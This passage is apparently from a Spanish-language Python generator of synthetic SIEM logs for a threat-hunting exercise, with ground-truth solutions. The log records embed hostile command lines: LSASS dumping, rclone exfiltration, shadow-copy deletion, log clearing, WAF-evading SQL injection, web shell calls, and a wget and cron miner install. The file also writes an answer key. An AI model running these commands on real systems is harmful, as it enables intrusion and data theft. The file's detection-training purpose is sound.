        self.add("dns", t2 + dt.timedelta(seconds=1), {"servidor_dns": "SRV-DC01", "ip_cliente": ip, "host_cliente": host, "consulta": ATQ["c2_dom"], "tipo": "A",
                 "respuesta": ATQ["c2_ip"], "rcode": "NOERROR"}, m("Comando y control", "T1071.004", "Consulta DNS al dominio del atacante"))
        self.add("proxy", t2 + dt.timedelta(seconds=2), {"proxy": "PRX-01", "ip_cliente": ip, "usuario": U, "metodo": "GET", "url": f"https://{ATQ['c2_dom']}/a.ps1",
                 "host": ATQ["c2_dom"], "codigo_http": 200, "bytes": 48213, "user_agent": "Mozilla/5.0 (Windows NT; Windows NT 10.0; es-CO) WindowsPowerShell/5.1.19041.3803",
                 "categoria": "Sin categoría", "accion": "permitido", "tipo_contenido": "text/plain"}, m("Ejecución", "T1105", "Descarga de la segunda etapa por PowerShell"))
        exe = f"C:\\Users\\{u}\\AppData\\Roaming\\Microsoft\\svchost-update.exe"
        h_rat = self.sha256()
        self.add("sysmon", t2 + dt.timedelta(seconds=9), {"host": host, "EventID": 11, "Image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
                 "User": U, "TargetFilename": exe}, m("Ejecución", "T1105", "Escritura del troyano de acceso remoto en AppData"))
        self.add("sysmon", t2 + dt.timedelta(seconds=12), {"host": host, "EventID": 1, "Image": exe, "CommandLine": f"\"{exe}\"",
                 "ParentImage": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", "User": U, "ProcessGuid": "{" + self.uid().upper() + "}",
                 "ProcessId": 9032, "Hashes": f"SHA256={h_rat}"}, m("Ejecución", "T1036.005", "Ejecución del troyano con nombre que imita un binario del sistema"))
        self.add("sysmon", t2 + dt.timedelta(seconds=15), {"host": host, "EventID": 13, "Image": exe, "User": U, "EventType": "SetValue",
                 "TargetObject": f"HKU\\S-1-5-21-1111111111-2222222222-3333333333-1112\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\WindowsUpdateHelper",
                 "Details": exe}, m("Persistencia", "T1547.001", "Persistencia en la clave Run del usuario"))
        tt = t2 + dt.timedelta(seconds=18)
        cmd_tarea = f"schtasks /create /tn \"\\Microsoft\\Windows\\UpdateHelper\" /tr \"{exe}\" /sc onlogon /rl highest /f"
        self.add("sysmon", tt, {"host": host, "EventID": 1, "Image": "C:\\Windows\\System32\\schtasks.exe", "CommandLine": cmd_tarea, "ParentImage": exe, "User": U,
                 "ProcessGuid": "{" + self.uid().upper() + "}", "ProcessId": 9188, "Hashes": f"SHA256={self.sha256()}"}, m("Persistencia", "T1053.005", "Tarea programada para persistencia"))
        self.add("windows_security", tt + dt.timedelta(seconds=1), {"host": host, "canal": "Security", "EventID": 4698, "descripcion": "Tarea programada creada",
                 "SubjectUserName": u, "TargetDomainName": DOM, "TaskName": "\\Microsoft\\Windows\\UpdateHelper", "CommandLine": exe},
                 m("Persistencia", "T1053.005", "Evento 4698 de la tarea programada maliciosa"))
        # balizas C2 cada ~60 s hasta el día siguiente
        tb = t2 + dt.timedelta(seconds=30); fin = INICIO + dt.timedelta(days=3, hours=9)
        n = 0
        while tb < fin:
            if n % 6 == 0:
                self.add("firewall", tb, {"dispositivo": "FW-BOG-01", "accion": "allow", "regla": "LAN-a-Internet-web", "zona_origen": "LAN", "zona_destino": "INTERNET",
                         "ip_origen": ip, "puerto_origen": self.r.randint(49152, 65535), "ip_destino": ATQ["c2_ip"], "puerto_destino": 443, "protocolo": "tcp",
                         "aplicacion": "ssl", "usuario": U, "bytes_enviados": self.r.randint(380, 520), "bytes_recibidos": self.r.randint(240, 420),
                         "duracion_s": 1, "pais_destino": "Países Bajos"}, m("Comando y control", "T1071.001", "Baliza periódica al servidor de comando y control"))
            if n % 30 == 0:
                self.add("sysmon", tb, {"host": host, "EventID": 3, "Image": exe, "User": U, "Protocol": "tcp", "Initiated": True, "SourceIp": ip,
                         "SourcePort": self.r.randint(49152, 65535), "DestinationIp": ATQ["c2_ip"], "DestinationHostname": ATQ["c2_dom"], "DestinationPort": 443},
                         m("Comando y control", "T1071.001", "Conexión del troyano al servidor de comando y control"))
            tb += dt.timedelta(seconds=60 + self.r.randint(-7, 7)); n += 1
        # descubrimiento
        td = t0 + dt.timedelta(minutes=55)
        for i, c in enumerate(["whoami /all", "net group \"Domain Admins\" /domain", "nltest /dclist:andina", "net view \\\\SRV-FS01"]):
            img = "C:\\Windows\\System32\\" + c.split()[0] + ".exe"
            self.add("sysmon", td + dt.timedelta(seconds=40 * i), {"host": host, "EventID": 1, "Image": img, "CommandLine": c,
                     "ParentImage": "C:\\Windows\\System32\\cmd.exe", "User": U, "ProcessGuid": "{" + self.uid().upper() + "}",
                     "ProcessId": 9300 + i, "Hashes": f"SHA256={self.sha256()}"}, m("Descubrimiento", "T1087.002" if "group" in c else "T1018" if "nltest" in c or "view" in c else "T1033", f"Comando de reconocimiento: {c}"))
        # volcado de LSASS
        tl = t0 + dt.timedelta(minutes=72)
        self.add("sysmon", tl, {"host": host, "EventID": 1, "Image": "C:\\Windows\\System32\\rundll32.exe",
                 "CommandLine": "rundll32.exe C:\\Windows\\System32\\comsvcs.dll, MiniDump 712 C:\\ProgramData\\Intel\\dbg.dmp full",
                 "ParentImage": exe, "User": U, "ProcessGuid": "{" + self.uid().upper() + "}", "ProcessId": 9412, "Hashes": f"SHA256={self.sha256()}"},
                 m("Acceso a credenciales", "T1003.001", "Volcado de memoria de LSASS con comsvcs.dll"))
        self.add("sysmon", tl + dt.timedelta(seconds=1), {"host": host, "EventID": 10, "SourceImage": "C:\\Windows\\System32\\rundll32.exe",
                 "TargetImage": "C:\\Windows\\System32\\lsass.exe", "GrantedAccess": "0x1fffff", "User": U},
                 m("Acceso a credenciales", "T1003.001", "Acceso total al proceso lsass.exe"))
        self.add("edr_alertas", tl + dt.timedelta(seconds=3), {"host": host, "usuario": U, "severidad": "alta", "nombre_alerta": "Posible volcado de credenciales de LSASS",
                 "tecnica_attack": "T1003.001", "proceso": "rundll32.exe", "linea_comandos": "rundll32.exe C:\\Windows\\System32\\comsvcs.dll, MiniDump 712 C:\\ProgramData\\Intel\\dbg.dmp full",
                 "hash_sha256": self.sha256(), "accion": "detectado", "estado": "nuevo"}, m("Acceso a credenciales", "T1003.001", "Alerta del EDR por volcado de LSASS (no bloqueado)"))
        # movimiento lateral con cuenta administrativa
        tm = t0 + dt.timedelta(minutes=95)
        self.add("windows_security", tm, {"host": "SRV-FS01", "canal": "Security", "EventID": 4624, "descripcion": "Inicio de sesión correcto", "TargetUserName": "adm.carlos",
                 "TargetDomainName": DOM, "LogonType": 3, "IpAddress": ip, "WorkstationName": host, "AuthenticationPackageName": "NTLM"},
                 m("Movimiento lateral", "T1078.002", "Inicio de sesión de red de adm.carlos desde la estación de laura.gomez"))
        self.add("windows_security", tm + dt.timedelta(seconds=1), {"host": "SRV-FS01", "canal": "Security", "EventID": 4672, "descripcion": "Privilegios especiales asignados",
                 "SubjectUserName": "adm.carlos", "TargetDomainName": DOM, "PrivilegeList": "SeBackupPrivilege SeRestorePrivilege SeDebugPrivilege"},
                 m("Movimiento lateral", "T1078.002", "Privilegios especiales para la cuenta robada"))
        self.add("windows_security", tm + dt.timedelta(seconds=4), {"host": "SRV-FS01", "canal": "System", "EventID": 7045, "descripcion": "Servicio instalado",
                 "ServiceName": "PSEXESVC", "ImagePath": "%SystemRoot%\\PSEXESVC.exe", "SubjectUserName": "adm.carlos"},
                 m("Movimiento lateral", "T1569.002", "Servicio de ejecución remota instalado en el servidor de archivos"))
        self.add("sysmon", tm + dt.timedelta(seconds=6), {"host": "SRV-FS01", "EventID": 1, "Image": "C:\\Windows\\System32\\cmd.exe", "CommandLine": "cmd.exe",
                 "ParentImage": "C:\\Windows\\PSEXESVC.exe", "User": f"{DOM}\\adm.carlos", "ProcessGuid": "{" + self.uid().upper() + "}", "ProcessId": 4420,
                 "Hashes": f"SHA256={self.sha256()}"}, m("Movimiento lateral", "T1021.002", "Consola remota en SRV-FS01 vía servicio de ejecución remota"))
        # recolección y exfiltración
        tc = t0 + dt.timedelta(minutes=120)
        self.add("sysmon", tc, {"host": "SRV-FS01", "EventID": 1, "Image": "C:\\ProgramData\\7za.exe",
                 "CommandLine": "C:\\ProgramData\\7za.exe a -pAndina2026! C:\\ProgramData\\f.7z D:\\Compartido\\Finanzas D:\\Compartido\\RRHH",
                 "ParentImage": "C:\\Windows\\System32\\cmd.exe", "User": f"{DOM}\\adm.carlos", "ProcessGuid": "{" + self.uid().upper() + "}", "ProcessId": 4580,
                 "Hashes": f"SHA256={self.sha256()}"}, m("Recolección", "T1560.001", "Compresión con contraseña de carpetas de Finanzas y RRHH"))
        te = tc + dt.timedelta(minutes=18)
        self.add("sysmon", te, {"host": "SRV-FS01", "EventID": 1, "Image": "C:\\ProgramData\\rclone.exe",
                 "CommandLine": "C:\\ProgramData\\rclone.exe copy C:\\ProgramData\\f.7z remoto:respaldo --config C:\\ProgramData\\rc.conf --transfers 8 -q",
                 "ParentImage": "C:\\Windows\\System32\\cmd.exe", "User": f"{DOM}\\adm.carlos", "ProcessGuid": "{" + self.uid().upper() + "}", "ProcessId": 4711,
                 "Hashes": f"SHA256={self.sha256()}"}, m("Exfiltración", "T1567.002", "Exfiltración con rclone a almacenamiento en la nube"))
        self.add("dns", te + dt.timedelta(seconds=1), {"servidor_dns": "SRV-DC01", "ip_cliente": SERVIDORES["SRV-FS01"], "host_cliente": "SRV-FS01",
                 "consulta": ATQ["exfil_dom"], "tipo": "A", "respuesta": ATQ["exfil_ip"], "rcode": "NOERROR"}, m("Exfiltración", "T1567.002", "Resolución del servicio de almacenamiento usado para exfiltrar"))
        for i in range(8):
            self.add("firewall", te + dt.timedelta(seconds=3 + i), {"dispositivo": "FW-BOG-01", "accion": "allow", "regla": "Servidores-a-Internet-actualizaciones",
                     "zona_origen": "SERVIDORES", "zona_destino": "INTERNET", "ip_origen": SERVIDORES["SRV-FS01"], "puerto_origen": self.r.randint(49152, 65535),
                     "ip_destino": ATQ["exfil_ip"], "puerto_destino": 443, "protocolo": "tcp", "aplicacion": "ssl", "usuario": f"{DOM}\\adm.carlos",
                     "bytes_enviados": self.r.randint(520_000_000, 610_000_000), "bytes_recibidos": self.r.randint(900_000, 2_000_000), "duracion_s": self.r.randint(700, 900),
                     "pais_destino": "Estados Unidos"}, m("Exfiltración", "T1567.002", "Sesiones con gran volumen de datos enviados desde el servidor de archivos"))
        # preparación del ransomware (madrugada del jueves)
        tr = INICIO + dt.timedelta(days=3, hours=7, minutes=10)
        pasos = [("C:\\Windows\\System32\\vssadmin.exe", "vssadmin.exe delete shadows /all /quiet", "T1490", "Borrado de instantáneas de volumen"),
                 ("C:\\Windows\\System32\\bcdedit.exe", "bcdedit.exe /set {default} recoveryenabled no", "T1490", "Desactivación de la recuperación de Windows"),
                 ("C:\\Windows\\System32\\wevtutil.exe", "wevtutil.exe cl Security", "T1070.001", "Borrado del registro de seguridad")]
        for i, (img, cmd, tec, d) in enumerate(pasos):
            self.add("sysmon", tr + dt.timedelta(seconds=25 * i), {"host": "SRV-FS01", "EventID": 1, "Image": img, "CommandLine": cmd, "ParentImage": "C:\\Windows\\System32\\cmd.exe",
                     "User": f"{DOM}\\adm.carlos", "ProcessGuid": "{" + self.uid().upper() + "}", "ProcessId": 5100 + i, "Hashes": f"SHA256={self.sha256()}"},
                     m("Impacto", tec, d))
        self.add("windows_security", tr + dt.timedelta(seconds=51), {"host": "SRV-FS01", "canal": "Security", "EventID": 1102, "descripcion": "Registro de auditoría borrado",
                 "SubjectUserName": "adm.carlos", "TargetDomainName": DOM}, m("Evasión de defensas", "T1070.001", "Evento 1102: el registro de seguridad fue borrado"))
        self.add("edr_alertas", tr + dt.timedelta(seconds=2), {"host": "SRV-FS01", "usuario": f"{DOM}\\adm.carlos", "severidad": "critica",
                 "nombre_alerta": "Comportamiento de ransomware: borrado de instantáneas", "tecnica_attack": "T1490", "proceso": "vssadmin.exe",
                 "linea_comandos": "vssadmin.exe delete shadows /all /quiet", "hash_sha256": self.sha256(), "accion": "bloqueado", "estado": "nuevo"},
                 m("Impacto", "T1490", "El EDR bloquea el borrado de instantáneas y genera alerta crítica"))

    def e2_ataque_web(self):
        E = "02-ataque-web"
        ip = ATQ["web_ip"]; ua_scan = "sqlmap/1.8.2#stable (https://sqlmap.org)"
        t = INICIO + dt.timedelta(days=1, hours=3, minutes=12)
        m = lambda fase, tec, d: (E, fase, tec, d)
        rutas = ["/admin/", "/backup.zip", "/.git/config", "/config.php.bak", "/api/v1/usuarios", "/server-status", "/.env", "/robots.txt"]
        for i in range(60):
            uri = self.r.choice(rutas)
            bloqueado = uri in ("/.git/config", "/.env", "/backup.zip", "/config.php.bak")
            self.add("waf", t + dt.timedelta(seconds=2 * i), self.waf(t, ip, "GET", uri, "", "Mozilla/5.0 (compatible; Nmap Scripting Engine)",
                     "BLOCK" if bloqueado else "ALLOW", "AWS-AWSManagedRulesKnownBadInputsRuleSet" if bloqueado else "Default_Action", "Alemania"),
                     m("Reconocimiento", "T1595.003", f"Escaneo de rutas: {uri}"))
        t2 = t + dt.timedelta(minutes=8)
        cargas = ["guia=1' OR '1'='1", "guia=1 UNION SELECT NULL,NULL,NULL--", "guia=1 AND SLEEP(5)", "guia=1;DROP TABLE envios--",
                  "guia=1' AND extractvalue(1,concat(0x7e,version()))--", "guia=1 UNION ALL SELECT table_name,2,3 FROM information_schema.tables--"]
        for i in range(140):
            q = self.r.choice(cargas)
            self.add("waf", t2 + dt.timedelta(seconds=3 * i), self.waf(t2, ip, "GET", "/rastreo", q, ua_scan, "BLOCK", "AWS-AWSManagedRulesSQLiRuleSet", "Alemania"),
                     m("Acceso inicial", "T1190", "Intento de inyección SQL bloqueado por el WAF"))
        # evasión exitosa por comentarios y codificación
        t3 = t2 + dt.timedelta(minutes=9)
        evasiones = ["guia=1%2F%2A%2A%2FuNiOn%2F%2A%2A%2FsElEcT%2F%2A%2A%2Fusuario,clave,3%2F%2A%2A%2Ffrom%2F%2A%2A%2Fclientes--",
                     "guia=1%2F%2A%2A%2FuNiOn%2F%2A%2A%2FsElEcT%2F%2A%2A%2Femail,telefono,3%2F%2A%2A%2Ffrom%2F%2A%2A%2Fclientes--"]
        for i, q in enumerate(evasiones):
            tt = t3 + dt.timedelta(seconds=40 * i)
            ua2 = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/122.0.0.0 Safari/537.36"
            self.add("waf", tt, self.waf(tt, ip, "GET", "/rastreo", q, ua2, "ALLOW", "Default_Action", "Alemania"),
                     m("Acceso inicial", "T1190", "Inyección SQL con ofuscación que evade el WAF"))
            self.add("servidor_web", tt + dt.timedelta(milliseconds=180), {"servidor": "SRV-WEB01", "host": f"tienda.{DOMINIO}", "ip_cliente": ip, "metodo": "GET",
                     "uri": "/rastreo", "query": q, "codigo": 200, "bytes": 1_480_000 + i * 220_000, "tiempo_ms": 2300, "user_agent": ua2},
                     m("Recolección", "T1213", "Respuesta de gran tamaño: probable extracción de datos de clientes"))
        # web shell
        t4 = t3 + dt.timedelta(minutes=6)
        self.add("waf", t4, self.waf(t4, ip, "POST", "/static/uploads/img_7781.php", "c=whoami", "curl/8.4.0", "ALLOW", "Default_Action", "Alemania"),
                 m("Persistencia", "T1505.003", "Solicitud a un archivo PHP en la carpeta de cargas (web shell)"))
        self.add("servidor_web", t4 + dt.timedelta(milliseconds=90), {"servidor": "SRV-WEB01", "host": f"tienda.{DOMINIO}", "ip_cliente": ip, "metodo": "POST",
                 "uri": "/static/uploads/img_7781.php", "query": "c=whoami", "codigo": 200, "bytes": 21, "tiempo_ms": 40, "user_agent": "curl/8.4.0"},
                 m("Persistencia", "T1505.003", "La web shell responde"))

    def e3_llave_aws(self):
        E = "03-llave-aws-expuesta"; ip = ATQ["aws_ip"]; ua = "aws-cli/2.13.25 Python/3.11.6 Linux/6.2.0 exe/x86_64.kali.2023"
        t = INICIO + dt.timedelta(days=3, hours=4, minutes=2)
        arn = "arn:aws:iam::111122223333:user/ci-deploy"
        m = lambda fase, tec, d: (E, fase, tec, d)
        pasos = [
            (0, "sts.amazonaws.com", "GetCallerIdentity", "us-east-1", True, {}, None, None, ("Descubrimiento", "T1087.004", "Verificación de la identidad de la llave robada")),
            (40, "iam.amazonaws.com", "ListUsers", "us-east-1", True, {}, None, None, ("Descubrimiento", "T1087.004", "Enumeración de usuarios de IAM")),
            (65, "iam.amazonaws.com", "ListAttachedUserPolicies", "us-east-1", True, {"userName": "ci-deploy"}, None, None, ("Descubrimiento", "T1069.003", "Revisión de permisos de la llave")),
            (120, "s3.amazonaws.com", "ListBuckets", "sa-east-1", True, {}, None, None, ("Descubrimiento", "T1619", "Enumeración de buckets")),
            (180, "s3.amazonaws.com", "GetObject", "sa-east-1", True, {"bucketName": "andina-respaldos", "key": "db/clientes_2026-03-01.sql.gz"}, None, None, ("Exfiltración", "T1530", "Descarga de un respaldo de base de datos")),
            (260, "iam.amazonaws.com", "CreateUser", "us-east-1", False, {"userName": "backup-svc"}, {"user": {"userName": "backup-svc"}}, None, ("Persistencia", "T1136.003", "Creación de un usuario de IAM para persistencia")),
            (290, "iam.amazonaws.com", "AttachUserPolicy", "us-east-1", False, {"userName": "backup-svc", "policyArn": "arn:aws:iam::aws:policy/AdministratorAccess"}, None, None, ("Escalada de privilegios", "T1098.003", "Asignación de AdministratorAccess al usuario nuevo")),
            (310, "iam.amazonaws.com", "CreateAccessKey", "us-east-1", False, {"userName": "backup-svc"}, {"accessKey": {"accessKeyId": "AKIAIOSFODNN7BACKUPX", "status": "Active"}}, None, ("Persistencia", "T1098.001", "Creación de llave de acceso para el usuario nuevo")),
            (400, "cloudtrail.amazonaws.com", "StopLogging", "sa-east-1", False, {"name": "andina-trail"}, None, ("AccessDenied", "User is not authorized to perform: cloudtrail:StopLogging"), ("Evasión de defensas", "T1562.008", "Intento fallido de detener CloudTrail")),
        ]
        for seg, src, ev, reg, ro, req, resp, err, mal in pasos:
            tt = t + dt.timedelta(seconds=seg)
            self.add("aws_cloudtrail", tt, self.ct(tt, "IAMUser", arn, "ci-deploy", src, ev, reg, ip, ua, ro, req, resp, err), m(*mal))
        arn2 = "arn:aws:iam::111122223333:user/backup-svc"
        for i, reg in enumerate(["sa-east-1", "us-east-1", "us-west-2"]):
            tt = t + dt.timedelta(minutes=12 + i)
            e = self.ct(tt, "IAMUser", arn2, "backup-svc", "ec2.amazonaws.com", "RunInstances", reg, ip, ua, False,
                        {"instanceType": "p3.8xlarge", "minCount": 4, "maxCount": 4, "imageId": "ami-0abcdef1234567890"},
                        {"instancesSet": {"items": [{"instanceId": f"i-0{self.r.getrandbits(60):015x}"[:19]}]}})
            e["userIdentity"]["accessKeyId"] = "AKIAIOSFODNN7BACKUPX"
            self.add("aws_cloudtrail", tt, e, m("Impacto", "T1496", f"Lanzamiento de instancias GPU en {reg} (probable criptominería)"))

    def e4_cuenta_azure(self):
        E = "04-compromiso-cuenta-m365"; m = lambda fase, tec, d: (E, fase, tec, d)
        t = INICIO + dt.timedelta(days=4, hours=6, minutes=30)
        ips = [f"198.51.100.{i}" for i in range(151, 171)]
        for i in range(220):  # rociado de contraseñas
            u = USUARIOS[i % len(USUARIOS)]
            tt = t + dt.timedelta(seconds=11 * i)
            self.add("azure_entra_signin", tt, self.signin(tt, u, "Office 365 Exchange Online", self.r.choice(ips), "Ámsterdam", "NL", 50126,
                     "singleFactorAuthentication", "Exchange ActiveSync", "Linux", "medium", True), m("Acceso a credenciales", "T1110.003", "Rociado de contraseñas contra cuentas de la organización"))
        u = "marta.rios"; tt = t + dt.timedelta(minutes=48)
        for k in range(5):  # fatiga de MFA
            self.add("azure_entra_signin", tt + dt.timedelta(seconds=40 * k), self.signin(tt, u, "Office 365 Exchange Online", ATQ["azure_ok"], "Ámsterdam", "NL",
                     500121, "multiFactorAuthentication", "Browser", "Windows 10", "high"), m("Acceso a credenciales", "T1621", "Solicitudes repetidas de MFA rechazadas (fatiga de MFA)"))
        ok = tt + dt.timedelta(minutes=4)
        self.add("azure_entra_signin", ok, self.signin(ok, u, "Office 365 Exchange Online", ATQ["azure_ok"], "Ámsterdam", "NL", 0, "multiFactorAuthentication",
                 "Browser", "Windows 10", "high"), m("Acceso inicial", "T1078.004", "Inicio de sesión exitoso tras aceptar la notificación de MFA"))
        self.add("azure_entra_audit", ok + dt.timedelta(minutes=3), self.audit(ok, "Consent to application", "ApplicationManagement", u, ATQ["azure_ok"],
                 ATQ["app_consent"], "ServicePrincipal", [{"displayName": "ConsentAction.Permissions", "newValue": "Mail.Read Mail.Send offline_access User.Read"}]),
                 m("Persistencia", "T1528", "Consentimiento a una aplicación con permisos de correo"))
        self.add("m365_audit", ok + dt.timedelta(minutes=6), self.m365(ok, "New-InboxRule", u, ATQ["azure_ok"], "Exchange",
                 [{"Name": "Name", "Value": "."}, {"Name": "From", "Value": f"pagos@cliente-mayorista.example"}, {"Name": "MoveToFolder", "Value": "RSS Feeds"},
                  {"Name": "MarkAsRead", "Value": "True"}]), m("Evasión de defensas", "T1564.008", "Regla que oculta las respuestas del cliente en la carpeta RSS"))
        self.add("m365_audit", ok + dt.timedelta(minutes=7), self.m365(ok, "New-InboxRule", u, ATQ["azure_ok"], "Exchange",
                 [{"Name": "Name", "Value": ".."}, {"Name": "SubjectContainsWords", "Value": "factura;pago;transferencia"},
                  {"Name": "ForwardTo", "Value": "marta.rios.finanzas@correo-gratis.example"}]), m("Recolección", "T1114.003", "Regla de reenvío externo de correos de pagos"))
        for k in range(30):
            self.add("m365_audit", ok + dt.timedelta(minutes=8, seconds=10 * k), self.m365(ok, "MailItemsAccessed", u, ATQ["azure_ok"], "Exchange", []),
                     m("Recolección", "T1114.002", "Acceso masivo a correos desde la IP del atacante"))
        env = ok + dt.timedelta(hours=1, minutes=10)
        self.add("m365_audit", env, self.m365(env, "Send", u, ATQ["azure_ok"], "Exchange",
                 [{"Name": "Subject", "Value": "Actualización de datos bancarios para pagos"}, {"Name": "To", "Value": "tesoreria@cliente-mayorista.example"}]),
                 m("Impacto", "T1656", "Correo fraudulento de cambio de cuenta bancaria enviado desde la cuenta comprometida"))

    def e5_ssh_linux(self):
        E = "05-fuerza-bruta-ssh"; h, _ = LINUX; ip = ATQ["ssh_ip"]; m = lambda fase, tec, d: (E, fase, tec, d)
        t = INICIO + dt.timedelta(days=0, hours=8, minutes=40)
        for i in range(380):
            usr = self.r.choice(["deploy", "root", "admin", "ubuntu", "deploy", "deploy"])
            tt = t + dt.timedelta(seconds=2 * i)
            self.add("linux_auth", tt, {"host": h, "proceso": "sshd", "pid": 20000 + i, "usuario": usr, "ip_origen": ip, "resultado": "fallo",
                     "mensaje": f"Failed password for {usr} from {ip} port {self.r.randint(30000,60000)} ssh2"}, m("Acceso a credenciales", "T1110.001", "Intento de fuerza bruta por SSH"))
            if i % 4 == 0:
                self.add("firewall", tt, {"dispositivo": "FW-BOG-01", "accion": "allow", "regla": "Internet-a-DMZ-ssh-temporal", "zona_origen": "INTERNET", "zona_destino": "DMZ",
                         "ip_origen": ip, "puerto_origen": self.r.randint(30000, 60000), "ip_destino": IP_PUBLICA_TIENDA, "puerto_destino": 22, "protocolo": "tcp",
                         "aplicacion": "ssh", "usuario": "", "bytes_enviados": 2100, "bytes_recibidos": 3200, "duracion_s": 2, "pais_destino": "Colombia"},
                         m("Acceso a credenciales", "T1110.001", "Conexiones SSH entrantes permitidas por una regla temporal"))
        ok = t + dt.timedelta(seconds=2 * 380 + 5)
        self.add("linux_auth", ok, {"host": h, "proceso": "sshd", "pid": 20500, "usuario": "deploy", "ip_origen": ip, "resultado": "exito",
                 "mensaje": f"Accepted password for deploy from {ip} port 51544 ssh2"}, m("Acceso inicial", "T1078.003", "Acceso exitoso con contraseña de la cuenta deploy"))
        cmds = [("/usr/bin/wget -q http://" + ATQ["miner_dom"] + "/x -O /tmp/.x", "T1105", "Descarga de un minero de criptomonedas"),
                ("/usr/bin/chmod +x /tmp/.x", "T1222.002", "Permisos de ejecución al binario"),
                ("/usr/bin/crontab -l ; echo '*/5 * * * * /tmp/.x -o " + ATQ["miner_dom"] + ":3333' | crontab -", "T1053.003", "Persistencia con cron")]
        for i, (c, tec, d) in enumerate(cmds):
            self.add("linux_auth", ok + dt.timedelta(minutes=2, seconds=30 * i), {"host": h, "proceso": "sudo", "pid": 20600 + i, "usuario": "deploy", "ip_origen": "",
                     "resultado": "info", "mensaje": f"deploy : TTY=pts/1 ; PWD=/home/deploy ; USER=root ; COMMAND={c}"}, m("Ejecución", tec, d))
        tf = ok + dt.timedelta(minutes=5)
        while tf < ok + dt.timedelta(hours=30):
            self.add("firewall", tf, {"dispositivo": "FW-BOG-01", "accion": "allow", "regla": "DMZ-a-Internet", "zona_origen": "DMZ", "zona_destino": "INTERNET",
                     "ip_origen": LINUX[1], "puerto_origen": self.r.randint(40000, 60000), "ip_destino": ATQ["miner_ip"], "puerto_destino": 3333, "protocolo": "tcp",
                     "aplicacion": "unknown-tcp", "usuario": "", "bytes_enviados": self.r.randint(2000, 6000), "bytes_recibidos": self.r.randint(3000, 9000),
                     "duracion_s": 300, "pais_destino": "Desconocido"}, m("Impacto", "T1496", "Conexión persistente al pool de minería"))
            tf += dt.timedelta(minutes=5)

    # ======================================================== escritura
    def escribir(self, salida):
        base = Path(salida)
        for fuente, eventos in self.fuentes.items():
            eventos.sort(key=lambda e: e["_t"])
            d = base / "fuentes" / fuente.replace("_", "-")
            d.mkdir(parents=True, exist_ok=True)
            limpios = []
            for e in eventos:
                t = e.pop("_t")
                if fuente == "aws_cloudtrail":
                    e["eventID"] = e["evento_id"]
                    limpios.append(e)
                    continue
                campo = {"azure_entra_signin": "createdDateTime", "azure_entra_audit": "activityDateTime", "m365_audit": "CreationTime"}.get(fuente)
                if campo:
                    limpios.append({"evento_id": e.pop("evento_id"), **e})
                elif fuente == "waf":
                    limpios.append({"evento_id": e.pop("evento_id"), "timestamp": int(t.timestamp() * 1000), "formatVersion": 1, **e})
                elif fuente == "sysmon":
                    limpios.append({"evento_id": e.pop("evento_id"), "UtcTime": t.strftime("%Y-%m-%d %H:%M:%S.%f")[:-3], **e})
                else:
                    limpios.append({"evento_id": e.pop("evento_id"), "timestamp": self.iso(t), **e})
            with (d / f"{fuente.replace('_', '-')}.jsonl").open("w", encoding="utf-8") as h:
                for e in limpios:
                    h.write(json.dumps(e, ensure_ascii=False) + "\n")
            if fuente == "aws_cloudtrail":
                (d / "cloudtrail-formato-nativo.json").write_text(json.dumps({"Records": limpios}, ensure_ascii=False, indent=1), encoding="utf-8")
            planos = [aplanar(e) for e in limpios]
            cols = []
            for p in planos:
                for k in p:
                    if k not in cols:
                        cols.append(k)
            with (d / f"{fuente.replace('_', '-')}.csv").open("w", encoding="utf-8", newline="") as h:
                wr = csv.DictWriter(h, fieldnames=cols)
                wr.writeheader()
                wr.writerows(planos)
        sol = base / "soluciones"
        sol.mkdir(parents=True, exist_ok=True)
        self.verdad.sort(key=lambda v: v["timestamp"])
        with (sol / "verdad-terreno.csv").open("w", encoding="utf-8", newline="") as h:
            wr = csv.DictWriter(h, fieldnames=list(self.verdad[0]))
            wr.writeheader()
            wr.writerows(self.verdad)
        # líneas de tiempo condensadas por escenario (eventos repetidos agrupados)
        for esc in sorted({v["escenario"] for v in self.verdad}):
            filas, vistos = [], {}
            for v in (x for x in self.verdad if x["escenario"] == esc):
                k = (v["fuente"], v["descripcion"])
                if k in vistos:
                    vistos[k]["n"] += 1
                    vistos[k]["fin"] = v["timestamp"]
                    continue
                vistos[k] = {**v, "n": 1, "fin": v["timestamp"]}
                filas.append(vistos[k])
            lineas = [f"# Línea de tiempo · {esc}", "", "Generada automáticamente a partir de `verdad-terreno.csv`. Horas en UTC (Colombia = UTC−5).", "",
                      "| Inicio (UTC) | Fin (UTC) | Eventos | Fuente | Fase | Técnica | Descripción |", "|---|---|---|---|---|---|---|"]
            for f in filas:
                fin = f["fin"][11:19] if f["n"] > 1 else ""
                lineas.append(f"| {f['timestamp'][:19].replace('T', ' ')} | {fin} | {f['n']} | {f['fuente']} | {f['fase']} | {f['tecnica_attack']} | {f['descripcion']} |")
            (sol / f"linea-de-tiempo-{esc}.md").write_text("\n".join(lineas) + "\n", encoding="utf-8")
        return {f: len(v) for f, v in self.fuentes.items()}, len(self.verdad)


def aplanar(d, pref=""):
    r = {}
    for k, v in d.items():
        clave = f"{pref}{k}"
        if isinstance(v, dict):
            r.update(aplanar(v, clave + "."))
        elif isinstance(v, list):
            r[clave] = json.dumps(v, ensure_ascii=False)
        else:
            r[clave] = "" if v is None else v
    return r


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--salida", default=str(Path(__file__).resolve().parent.parent))
    ap.add_argument("--semilla", type=int, default=2026)
    a = ap.parse_args()
    g = Gen(a.semilla)
    g.fondo_endpoint(); g.fondo_red(); g.fondo_web(); g.fondo_correo(); g.fondo_cloud(); g.fondo_linux()
    g.e1_operacion_factura(); g.e2_ataque_web(); g.e3_llave_aws(); g.e4_cuenta_azure(); g.e5_ssh_linux()
    conteo, n = g.escribir(a.salida)
    for f, c in sorted(conteo.items()):
        print(f"{f:22s} {c:6d} eventos")
    print(f"{'TOTAL':22s} {sum(conteo.values()):6d} eventos · {n} maliciosos etiquetados")


if __name__ == "__main__":
    main()
